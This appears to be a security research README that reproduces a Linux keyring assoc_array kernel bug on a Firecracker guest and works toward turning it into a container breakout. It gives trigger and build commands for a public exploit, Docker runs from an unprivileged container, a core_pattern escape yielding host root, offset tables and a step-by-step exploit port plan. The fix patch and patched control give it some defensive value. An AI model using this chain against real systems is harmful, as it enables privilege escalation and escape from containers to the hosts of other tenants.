# assoc_array shortcut-chain bug — reproduction and breakout assessment

Reconstruction of the Linux keyring `assoc_array` shortcut/back-pointer bug
published in [`Rat5ak/ASSOC_ARRAY_SHORTCUT-CHAIN-EoP`](https://github.com/Rat5ak/ASSOC_ARRAY_SHORTCUT-CHAIN-EoP)
on a vmm/Firecracker guest, plus an assessment of using it for a container
breakout.

**Status**

| Stage | Result |
|-------|--------|
| Reproduce the kernel `BUG_ON()` in a vmm guest (unprivileged uid) | ✅ `kernel BUG at lib/assoc_array.c:1390` |
| Observe the corrupted tree walked by a reader | ✅ `keyring_gc` → `assoc_array_subtree_iterate` NULL deref |
| Patched-kernel control | ✅ fixed kernel inserts normally, no oops |
| Reachable from an unprivileged container | ✅ same BUG, uid 1000, `--cap-drop=ALL` |
| Full LPE on the vmm kernel | ⏳ primitives ported; final tree-shape/race re-derivation outstanding (§8) |
| Container breakout to host root | ⏳ requires the LPE port; escape primitive identified |

The bug has no CVE assigned. The fix is commit
[`48691075b0ad`](https://github.com/torvalds/linux/commit/48691075b0adc590a6831390723e3603dfca76fc)
("assoc_array: don't chain a new shortcut onto an existing one", Linus
Torvalds, reported by Nils Ollrogge). As of 2026-11-15 it is **not in
mainline and not in stable**, so every 6.12 kernel here is affected.

## 1. Root cause

`lib/assoc_array.c` is the RCU-safe radix tree used by keyrings. A shortcut
compresses a single-occupant subtree and must always point at a node.
Deletion can leave a plain node below a shortcut. If that node's leaves and
the next inserted key all agree on the segment, insertion replaces the node
with a new shortcut via `assoc_array_insert_shortcut()`. Before the fix the
new shortcut was installed as the *next node* of the existing shortcut,
creating shortcut → shortcut, which nothing expects:

- `assoc_array_walk()` indexes the second shortcut as if it were a node and
  follows a pointer from the wrong level (reader type confusion);
- `assoc_array_apply_edit()` hits its `BUG_ON()` while adjusting
  `nr_leaves_on_branch` on the same insertion.

The published trigger recipe is 16 keys that agree on hash bits 0–11, one
outlier that leaves them at bit 8 and is deleted, then one more key that
agrees with the 16.

The fix makes the new shortcut replace the existing one as well and takes a
second slot in `excised_meta[]`. For 6.12 the upstream patch's two comment
hunks do not apply cleanly (the core code hunk does); a minimal 6.12 patch is
in `scripts/fix_48691075b0ad-6.12.patch`.

## 2. Reproduction environment

vmm/Firecracker cannot boot the stock kernelCTF image: that config only has
virtio-pci, while vmm attaches disks/console as virtio-mmio, and it disables
the kernel `ip=` autoconfiguration that vmm uses for the guest NIC. Following
the same recipe already used for CVE-2026-80521 in this repo, we rebuilt the
exact kernelCTF LTS **6.12.114** config with:

- `CONFIG_VIRTIO_MMIO=y`
- `CONFIG_VIRTIO_MMIO_CMDLINE_DEVICES=y`
- `CONFIG_IP_PNP=y`

Everything else is the published kernelCTF config
(`https://storage.googleapis.com/kernelctf-build/releases/lts-6.12.114/.config`).
The vulnerable logic is untouched.

Importantly, on this rebuild the keyring symbols did **not** move, so the
exploit's published `lts-6.12.114` KASLR fingerprint profile works unmodified:

```
ffffffff81000000 T _text
ffffffff846f8590 d default_domain_tag.0
ffffffff846f8de0 D key_type_user
```

`order_dump` confirms the live assoc_array read order at slide 0 matches the
profile's candidate 0 byte-for-byte:

```
ORDER 12 6 5 19 25 31 4 28 37 0 7 35 27 3 2 40 38 24 1 17 18 22 34 30 15 39 41 44 14 10 26 16 42 43 13 21 33 11 9 8 36 32 29 23 20
```

Text KASLR is inert under Firecracker (the vmlinux is loaded directly and
`KASLR_FLAG` is never set), so `_text` stays at its link address and the
resolver reports `slide=0`.

### Build and boot

```sh
# on the test server (192.168.41.108)
mkdir -p ~/assoc-array
# config + COMMIT_INFO from the kernelCTF lts-6.12.114 release
cp lts-6.12.114.config ~/assoc-array/
cp fix_48691075b0ad-6.12.patch ~/assoc-array/
./scripts/build-kernel.sh all        # builds ...-fc and ...-fc-fixed

sudo vmm create --kernel kctf-lts-6.12.114-fc --image security-rootfs \
    --cpus 2 --memory 4096 assoc
sudo vmm start assoc
```

The exploit source is the upstream repo. Build it unchanged (the published
profile is already correct for this kernel):

```sh
git clone https://github.com/Rat5ak/ASSOC_ARRAY_SHORTCUT-CHAIN-EoP
make -C ASSOC_ARRAY_SHORTCUT-CHAIN-EoP/exploit
sudo vmm cp .../exploit assoc:/tmp/exploit
sudo vmm ssh assoc 'install -o ubuntu -g ubuntu -m0755 /tmp/exploit /home/ubuntu/'
```

## 3. Trigger

Run as the unprivileged `ubuntu` user (uid 1000):

```sh
sudo vmm ssh assoc 'runuser -u ubuntu -- /home/ubuntu/exploit --vuln-trigger lts-6.12.114'
```

Output and kernel log:

```
VULN_TRIGGER_READY profile=lts-6.12.114 slide=0 ring=874872402
Segmentation fault

kernel BUG at lib/assoc_array.c:1390!
Oops: invalid opcode: 0000 [#1] SMP NOPTI
CPU: 1 UID: 1000 PID: 500 Comm: exploit Not tainted 6.12.114 #1
RIP: 0010:assoc_array_apply_edit+0xfd/0x140
RAX: ffff8881037c6263 RBX: 0000000000000010 RCX: 0000000000000002
...
Call Trace:
 <TASK>
 __key_link+0x47/0x80
 __key_instantiate_and_link+0xa7/0x140
 __key_create_or_update+0x333/0x560
 key_create_or_update+0x14/0x20
 __do_sys_add_key+0x154/0x230
```

Only the inserting task dies; the guest survives. Full log:
`evidence/assoc-host-trigger.log`.

### Reader on the corrupted tree

The trigger also leaves the broken tree behind. The key garbage collector
walks it normally 5 minutes later; with a short GC delay it happens about one
second after the trigger:

```sh
sysctl -w kernel.panic_on_oops=0
echo 1 > /proc/sys/kernel/keys/gc_delay
```

```
BUG: kernel NULL pointer dereference, address: 0000000000000084
Workqueue: events key_garbage_collector
RIP: 0010:keyring_gc_check_iterator+0x17/0x70
RDI: 000000000000002c          <- bogus "leaf" from the wrong-level walk
Call Trace:
 assoc_array_subtree_iterate+0x63/0x120
 keyring_gc+0x43/0x80
 key_garbage_collector+0x35c/0x400
```

`RDI=0x2c` is the mis-parsed object pointer; the iterator reads
`0x2c + 0x58` and faults at `0x84`. This is the same wrong-level walk the
published exploit uses for its credential-alias gadget (there it parks a
reader in `key_link` on purpose). It also means a triggered guest eventually
wedges keyring GC, and in the default config (`panic_on_oops=1`) the oops
reboots the guest; set `panic_on_oops=0` when you want to keep it alive.

## 4. Patched control

`scripts/build-kernel.sh fixed` applies `48691075b0ad` and rebuilds. The key
symbols stay at the same addresses, so the same profile is used. The identical
trigger now inserts successfully and no kernel log is produced:

```
VULN_TRIGGER_READY profile=lts-6.12.114 slide=0 ring=1011226605
UNEXPECTED_VULN_TRIGGER_RETURN serial=896301223
vuln-trigger: Structure needs cleaning (-117)
```

`dmesg` is empty. This is a clean vulnerable/fixed differential.

## 5. Container reachability

The bug needs only `add_key(2)`/`keyctl(2)` on a per-process keyring. It does
**not** need user namespaces, capabilities, or a hostPath mount, so an
ordinary unprivileged container reaches the host kernel path.

Tested in the vulnerable guest with Docker:

```sh
# image containing the static exploit binary
tar -C imgroot -c . | docker import - assoc-trigger2

# default Docker seccomp: add_key is denied
docker run --rm --cap-drop=ALL -u 1000:1000 assoc-trigger2 /order_dump
#   add_key(keyring): Operation not permitted

# seccomp=unconfined: add_key works
docker run --rm --security-opt seccomp=unconfined --cap-drop=ALL \
    -u 1000:1000 assoc-trigger2 /order_dump
#   ORDER 12 6 5 ... (same fingerprint order as on the host)

# and the bug fires
docker run --rm --security-opt seccomp=unconfined --cap-drop=ALL \
    -u 1000:1000 assoc-trigger2 /ct-exploit --vuln-trigger lts-6.12.114
```

The oops identifies the container copy of the binary:

```
kernel BUG at lib/assoc_array.c:1390!
CPU: 0 UID: 1000 PID: 841 Comm: ct-exploit Not tainted 6.12.114 #1
RIP: 0010:assoc_array_apply_edit+0xfd/0x140
 __key_link+0x47/0x80
```

Evidence: `evidence/assoc-container-trigger2.log`.

Seccomp consequences:

- **Docker default profile** blocks `add_key`, `keyctl`, `request_key`
  (`EPERM`), so the exploit needs `--security-opt seccomp=unconfined`.
- **Kubernetes default** applies no seccomp profile on most clusters, so the
  same pod reaches the bug with no extra privileges.
- A cluster with `RuntimeDefault` / `seccompDefault: true` blocks it just like
  Docker; the pod must set `seccompProfile: Unconfined`.

The guest uses the kernelCTF config, which has `CONFIG_USER_NS=n`; the trigger
still works, confirming no user namespace is required.

## 6. Container breakout assessment

### 6.1 What the bug gives you

The full published chain does not corrupt memory directly. It parks a reader
inside `key_link` on the broken tree and makes it treat an attacker-owned
`user_key_payload` as a `struct key`. The fake key's `->user` pointer is set
to `cred - delta`; the kernel's own key-quota accounting then writes
`key_user.qnkeys`/`qnbytes` through that alias. With the right delta those
fields land in `cred->cap_permitted`/`cap_effective`, turning
`CapEff=0` into `CapEff=00000000ffffffff`: all capabilities 0–31, including
`CAP_SYS_ADMIN`, `CAP_SYS_MODULE`, `CAP_SYS_PTRACE`, `CAP_SETUID`.

It is a capability escalation, not a uid change. For a container breakout
that is enough: capability checks use the effective set, and the container
normally lives in the initial user namespace (Docker default, Kubernetes
without user-namespace isolation).

### 6.2 Escape primitive (no hostPath needed)

Do the escape **in process, before any `execve`**. `execve` recomputes
permitted/effective from the file and the (container-restricted) capability
bounding set, which would strip `CAP_SYS_ADMIN`.

Recommended primitive, because it needs only `CAP_SYS_ADMIN` and no host
mount and no host PID:

1. `mount("proc", "/tmp/p", "proc", 0, "")` — the mount is owned by the
   initial user namespace, so `CAP_SYS_ADMIN` in that namespace allows it.
2. Write `|/bin/sh -c '...'` to `/tmp/p/sys/kernel/core_pattern`. The core
   pattern helper is executed by the kernel in the initial namespaces, not
   the container's, so the payload runs as host root.
3. Crash a process in the same container. The helper runs on the host.

Caveats:

- User-namespace-isolated containers (`--userns-remap`, Kubernetes
  `hostUsers: false`) put the capability in a child userns; the same
  `CAP_SYS_ADMIN` is then namespaced and the escape fails.
- `RuntimeDefault` seccomp also blocks `mount`, so the pod must be
  `Unconfined` for this step (it already must be for `add_key`).
- Other routes exist with the same capability set (for example
  `CAP_SYS_MODULE` + `init_module` where seccomp permits it), but they are
  heavier and more kernel/config-dependent.

### 6.3 What still has to be built

The published **reproduction** triggers are kernel-specific in the easy way:
they only need the KASLR fingerprint (already correct for 6.12.114). The
published **full LPE** is tuned to a hardened 7.2-rc5 image and that image is
not in the repo, so it cannot run as-is. Porting it to 6.12.114 is the work
that stands between "bug reachable from a container" and "container breakout".

The port is mechanical in places and empirical in others. Measured deltas:

| Item | 7.2 target | 6.12.114 | Notes |
|------|-----------|----------|-------|
| `_text`, `key_type_user`, `default_domain_tag.0` | — | `ffffffff81000000`, `ffffffff846f8de0`, `ffffffff846f8590` | published profile works |
| `struct key->user` | `0x40` | `0x48` | all later fields shift +8 |
| `struct key` size | `0xd0` | `0xd8` | payload request 232 → 240 (still kmalloc-256) |
| `key_user.qnkeys/qnbytes` | `0x44/0x48` | `0x4c/0x50` | |
| `cred.cap_effective` | `0x40` | `0x40` | unchanged |
| fake `->user` offset | `cred-8` | `cred-0x10` | `build_direct_fake()` hardcodes `-8`, static asserts assume it |
| `struct file` | 176, cred `0x30`, freeptr `0x88` | 184, cred `0x38`, freeptr `0x98` | filp slab stride stays 192, 21/order-0 |
| slab/direct-map range | `0xfffffe80…` (5-level) | `0xffff8880…`–`0xffffc900…` (4-level) | `page_offset_base=0xffff888000000000` verified via `/proc/kcore` |
| static rodata targets | 7.2 `.rodata` | must be regenerated | current `integrated_targets_generated.h` embeds 7.2 addresses |

Additional findings from probing the running 6.12.114 guest:

- `kmalloc-256`: 256-byte objects, 16 per order-0 slab — matches the chain's
  payload geometry.
- `filp`: 184-byte objects, 192-byte stride, 21 per order-0 slab — matches
  the stride/count, but the credential and freepointer offsets change.
- The AF_ALG oracle is functional: `--afalg-freelist-control` matched all 16
  public control windows on this config.
- The live filp credential leak (`--filp-leak`) did **not** hit in 250
  attempts at the 7.2 timing offsets. This is the main unknown: either the
  retire/capture timing needs retuning or the filp geometry constants are
  wrong for 6.12. It is the first thing to fix in the port.
- Static K2 target descriptions can be regenerated from the new vmlinux
  `.rodata`: `scripts/scan_targets.py` finds 160 candidates at length ≥32,
  68 at ≥48, and 2 at ≥200 in the official 6.12.114 image. The chain only
  needs a handful.

Suggested port order:

1. Add `poc/target_lts_6.12.114.h` (draft constants included here), switch the
   full chain to it, replace `cred - 8` with `cred - H_KEY_USER_TO_CRED_DELTA`,
   update the static asserts, and use profile `lts-6.12.114`.
2. Regenerate the static `.rodata` target table with `scripts/scan_targets.py`
   and emit it in the `integrated_targets_generated.h` format.
3. Verify the real kmalloc-256 SLUB freepointer offset (the `-0x98` f_freeptr
   field and the SLUB `s->offset` are not necessarily the same) with a small
   in-guest probe; adjust `H_USER_PAYLOAD_FREEPTR`.
4. Retune `--filp-leak` (delay, attempts, CPU, retire count) until the cred
   scan hits; then retune the `K2_PREP_*`/pressure knobs for 2 vCPU.
5. Prove the capability write on the vulnerable kernel and run the same
   exploit on `kctf-lts-6.12.114-fc-fixed` as the negative control.
6. Only then add the in-process core_pattern escape and test it in a
   Kubernetes pod with `seccompProfile: Unconfined`.

Risks: the filp leak timing, container memcg effects on the AF_ALG/page
allocator during reclamation, and per-boot allocator placement. The key
payload (`kmalloc-256`) and `filp` caches are not memcg-accounted, which is
favourable for the container variant, but the AF_ALG skcipher allocations may
be. Budget days rather than hours for steps 3–5.

## 7. Full-chain port log (work in progress)

A 6.12.114 port of the full chain lives in `poc/src/`.  It is a working copy of
the upstream sources with the measured 6.12 changes applied; it builds and
runs, but does not yet complete the capability write.

**Done**

- `target_hardened.h` replaced with the 6.12.114 profile from
  `poc/target_lts_6.12.114.h`: key/key_user/file offsets, 4-level direct-map
  range, `H_KEY_USER_TO_CRED_DELTA=0x10`, `H_KEY_DATALEN=0x76`, static asserts
  and `cred - 8` sites updated.
- The static `.rodata` target table was regenerated from the Firecracker
  vmlinux (`scripts/gen_targets.py`; 160 targets, SHA-256 in the header).
- `--selftest` passes; `--integrated-selftest` passes for slide 0 (targets were
  generated for slide 0 because text KASLR is inert under Firecracker).
- The full chain reaches every capture gate:
  - public user geometry control: 16 windows, pass
  - quarantined payload capture: pass, freelist decoded
  - filp geometry control: 21 windows, pass
  - filp credential capture: **pass on the first attempt**, `cred` + 21 hits
    with `f_cred_offset=56`
  - source ring built, target selected, prep gate armed (`count=403` blocked in
    `key_link`)
- A park keyring with a real target-description key plus USER search/link
  permissions was added; the search then genuinely parks
  (`PREP_SEARCH_REF_HELD`), and a prep-gate ring can be used as the contended
  destination.

**Blockers found**

1. The integrated wrapper searches the **target** rodata description, but the
   isolated source ring only contains the class keys.  The search therefore
   returns `ENOKEY` and never reaches `key_link`; the updater's
   `PREP_TARGET_OWNER` search fails the same way (`PREP_TARGET_OWNER_FAIL
   rc=-126`).  Adding the real target key to the source ring makes the source
   preparation itself hit the `BUG_ON()` (the target insertion is already the
   vulnerable shape), so it cannot be used as a park key in that ring.
2. The fatal `BUG()` kills the whole thread group, not just the inserting
   thread.  The fatal insertion has to run in a forked child; a pthread is not
   enough.  `--head-chain` implements this.
3. The integrated chain's collision shape (`k2_build_direct_collision`, 17
   keys with **identical full hashes** and the fake leaf embedded in the
   description) does **not** trigger the 6.12 tree collapse: the fatal add
   returns normally (`HEAD_FATAL_RETURN`) even though the tree is in the
   post-outlier-deletion state.  The working `--vuln-trigger` uses the short
   shape from the report (keys colliding on the low hash byte, outlier at bit
   8 deleted, then one agreeing key), which does BUG at
   `lib/assoc_array.c:1390`.  The 6.12 port needs a collision shape that both
   triggers that path and puts the fake leaf where the mis-parsed shortcut
   reads it.
4. The upstream prep-gate/target-owner ordering assumes the target owner can be
   found in the source **before** the fatal insertion corrupts it, but the
   target key is not present then.  This ordering needs to be redesigned (place
   the fake first, then corrupt, then search) or replaced by the
   decoded-freelist-head approach.

**Re-derivation result (target-aligned trigger)**

The 6.12 trigger shape was re-derived by testing the exact `q%05x` bucket
algorithm against the selected target:

- The published integrated shape (17 descriptions with **identical full
  hashes**, fake leaf embedded in the description) does **not** trigger the
  6.12 collapse, even when brute-forcing all 18×17 outlier/final pairs
  (`--shape-search` reports `SHAPE_SEARCH_NONE`).
- The working recipe is the original short bucket shape, aligned to the
  **target's hash low byte**.  For static target index 1
  (`target_hash=0xc2c7574698ffd569`, low byte `0x69`), the bucket algorithm
  picks `same0=q0008f`-style counters, outlier bucket `q00084`, and triggers:

```
SHAPE_LOWBYTE low=0x69 rc=0
SHAPE class_hash=... target_hash=0xc2c7574698ffd569 ...
SHAPE_BUG signal=11
```

- A critical implementation detail: the ring must be built and the fatal
  insertion performed by the **same child process that owns the ring**.  A
  ring prepared by the parent and inherited by a fatal child did not trigger
  (likely possession/permission semantics on the inherited keyring), while the
  child-owned ring does.
- This gives a target-aligned trigger but not yet the fake leaf: the short
  bucket shape creates a small shortcut, so the fake leaf has to come from
  the shortcut's out-of-bounds `index_key[4]` slot (a neighbouring kmalloc-32
  object) rather than an in-bounds description prefix.  The next step is to
  build the ring in a child, link it into a parent-held keyring (so it
  survives the child's `BUG()`), and groom a kmalloc-32 user-key payload
  (`fake_leaf` at object offset 24) next to the shortcut.

**Short-chain implementation result**

The child-owned-ring design was implemented (`K2_SHORT_CHAIN=1` with
`--head-chain`): captures pass (after reparenting the support ring from the
session keyring to the process keyring to avoid an `EKEYREVOKED` collision),
the fake carrier is placed at the decoded freelist head, a kmalloc-32 spray of
8-byte `fake_leaf` payloads is laid down, two holes are freed for the final
key payload and shortcut, and the child performs the fatal insertion.  The
child-owned ring is in the shared process keyring, so the parent still holds it
after the child dies.

The shape now works on target 0 as well as target 1: with target 0
(`low=0x8f`) the child reaches the real bug:

```
SHORT_READY cred=0xffff888101698a80 payload=0xffff888108e9f300 fake=0xffff888108e9f318 target=0 low=0x8f
kernel BUG at lib/assoc_array.c:1390!
RIP: assoc_array_apply_edit+0xfd/0x140
__key_link+0x47/0x80
__key_instantiate_and_link+0xa7/0x140
__do_sys_add_key+0x154/0x230
```

**Remaining blocker: the fatal BUG leaks the source ring's `sem`.**  The child
dies inside `__key_link` while holding `down_write(&source->sem)`, so the
rwsem is never released.  The parent's subsequent keyring operations (and
sshd/PAM) wedge against that keyring state; the guest becomes unreachable
before the parent's search result can be read, even with stdout redirected to
`/tmp`.  The published design avoids depending on the source ring after the
BUG by having the reader already parked in `key_link` on the destination and
performing the fake `key_ref_put` there.  A next attempt should either:

- have the fake-put reader already parked in `key_link` on a *separate*
  destination before the fatal insertion (the upstream plan), so the effect
  happens without touching the leaked source semaphore; or
- perform the search/effect from a context that does not require the source
  keyring's semaphore and log the result through `/dev/kmsg`/serial before the
  keyring subsystem wedges.

The kmalloc-32 OOB slot-5 read is also unverified; the spray/adjacency may
need tuning once the post-BUG wedge is avoided.

**Simplified path attempted**

`--head-chain` uses the decoded freelist **head** as the fake leaf, places one
fake carrier payload there with a single `KEYCTL_UPDATE`, forks the fatal add,
and has the surviving parent search the corrupted ring.  It reaches the fatal
insertion but fails at blocker 3 (no `BUG_ON()` with the full-hash class
shape).  The next concrete step is to re-derive the class collision from the
working short trigger shape while embedding the fake leaf in the bits the
mis-parsed shortcut consumes.  The container breakout remains blocked on that.

## 8. Files

```
poc/
  src/                         ported full-chain sources (work in progress)
  Makefile                     builds poc/exploit from poc/src
  order_dump.c                 dump the 45-key assoc_array read order
  target_lts_6.12.114.h        full-chain constants used by poc/src
scripts/
  fetch-upstream.sh            clone the published exploit at the tested commit
  build-kernel.sh              6.12.114 kernelCTF rebuild (vuln + fixed)
  fix_48691075b0ad-6.12.patch  minimal 6.12 backport of the fix
  fix_48691075b0ad.patch       upstream 7.2 patch (reference)
  gen_profile.py               add a per-build KASLR profile to the exploit header
  scan_targets.py              scan for usable static .rodata targets
  gen_targets.py               emit integrated_targets_generated.h for a vmlinux
  (poc/src also carries --shape-test, --vuln-shape-test, --shape-search,
   --shape-test K2_SHAPE_LOWBYTE=... and --head-chain experiment modes)
  read_kvar.py                 read page_offset_base/vmalloc_base via /proc/kcore
evidence/
  assoc-host-trigger.log       host trigger oops (panic_on_oops=1, guest reboots)
  assoc-host-trigger-gc.log    host trigger + keyring_gc reader fault (RDI=0x2c)
  assoc-container-trigger.log  container trigger (Comm: exploit)
  assoc-container-trigger2.log container trigger (Comm: ct-exploit, uid 1000)
```

Run `scripts/fetch-upstream.sh` to obtain the upstream sources under
`upstream/`; that directory is development-only and not tracked here.
